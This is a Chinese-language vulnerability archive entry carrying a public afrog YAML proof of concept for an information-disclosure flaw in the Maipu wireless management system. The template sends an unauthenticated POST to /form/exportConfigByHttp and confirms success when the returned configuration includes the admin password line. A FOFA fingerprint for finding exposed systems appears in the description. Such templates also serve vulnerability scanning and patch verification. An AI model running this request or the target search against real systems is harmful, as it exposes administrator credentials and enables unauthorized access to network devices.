---
title: 'maipu-wuxian-exportconfigbyhttp-disclosure: 迈普无线管理系统存在信息泄露'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 迈普无线管理系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/maipu-wuxian-exportconfigbyhttp-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/LhFzt1ifZ7ntaOojElMtZvgy5JGqQSvQHIE7yGqkduq5wZJ45dERCh1KuD3P5bHGUeRFmqMB4BqNmoENi45jrwjPnZHV_J4AqoeRrUFpW-xmSEhZcR2hht_MH9jnUER0xbN402idTBYqJ8CDrk--bgA
references:
- https://cn-sec.com/archives/2993782.html
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://6cloudtech.com/portal/article/index/id/1324.html
- http://16hangbo.com/jsrz/956.html
- https://www.ddpoc.com/DVB-2021-301.html
- https://zhuanlan.zhihu.com/p/4249525215
- http://cn-sec.com/archives/tag/websec/page/2
- https://blog.csdn.net/qq_30817059
- https://cn-sec.com/archives/3021433.html
- https://www.zhousa.com/archives/54514.html
---

# maipu-wuxian-exportconfigbyhttp-disclosure: 迈普无线管理系统存在信息泄露

> 数据来源：[BiuPoC](https://poc.biu.life/ti/LhFzt1ifZ7ntaOojElMtZvgy5JGqQSvQHIE7yGqkduq5wZJ45dERCh1KuD3P5bHGUeRFmqMB4BqNmoENi45jrwjPnZHV_J4AqoeRrUFpW-xmSEhZcR2hht_MH9jnUER0xbN402idTBYqJ8CDrk--bgA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：迈普无线管理系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

迈普无线管理系统是迈普通信技术股份有限公司自主研发的一套高效、智能的无线网络管理平台。该系统支持对无线接入点（AP）、无线控制器（AC）等设备的集中管理和配置，提供丰富的业务类型和强大的管理功能。通过迈普无线管理系统，用户可以轻松实现无线网络的规划、部署、监控和维护，确保无线网络的高效、稳定运行fofa: fid="RXaCdQdVOS1+i76LqOo2aw=="

## PoC

```yaml
id: maipu-wuxian-exportconfigbyhttp-disclosure
info:
  name: 迈普无线管理系统存在信息泄露
  author: avic123
  severity: critical
  verified: true
  description: |
    迈普无线管理系统是迈普通信技术股份有限公司自主研发的一套高效、智能的无线网络管理平台。该系统支持对无线接入点（AP）、无线控制器（AC）等设备的集中管理和配置，提供丰富的业务类型和强大的管理功能。通过迈普无线管理系统，用户可以轻松实现无线网络的规划、部署、监控和维护，确保无线网络的高效、稳定运行
    fofa: fid="RXaCdQdVOS1+i76LqOo2aw=="
  reference:
    - https://cn-sec.com/archives/2993782.html
  tags: maipu,disclosure
  created: 2025/03/19

rules:
  r0:
    request:
      method: POST
      path: /form/exportConfigByHttp
      body: |
        Download_config=%E5%AF%BC%E5%87%BA
    expression: response.status == 200 && response.body.bcontains(b'Current configuration')&& response.body.bcontains(b'user admin privilege 15 password')
expression: r0()
```

独立文件：[`pocs/2025/2025_maipu-wuxian-exportconfigbyhttp-disclosure-迈普无线管理系统存在信息泄露.yaml`](../../pocs/2025/2025_maipu-wuxian-exportconfigbyhttp-disclosure-迈普无线管理系统存在信息泄露.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/maipu-wuxian-exportconfigbyhttp-disclosure.yaml
- https://cn-sec.com/archives/2993782.html
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://6cloudtech.com/portal/article/index/id/1324.html
- http://16hangbo.com/jsrz/956.html
- https://www.ddpoc.com/DVB-2021-301.html
- https://zhuanlan.zhihu.com/p/4249525215
- http://cn-sec.com/archives/tag/websec/page/2
- https://blog.csdn.net/qq_30817059
- https://cn-sec.com/archives/3021433.html
- https://www.zhousa.com/archives/54514.html
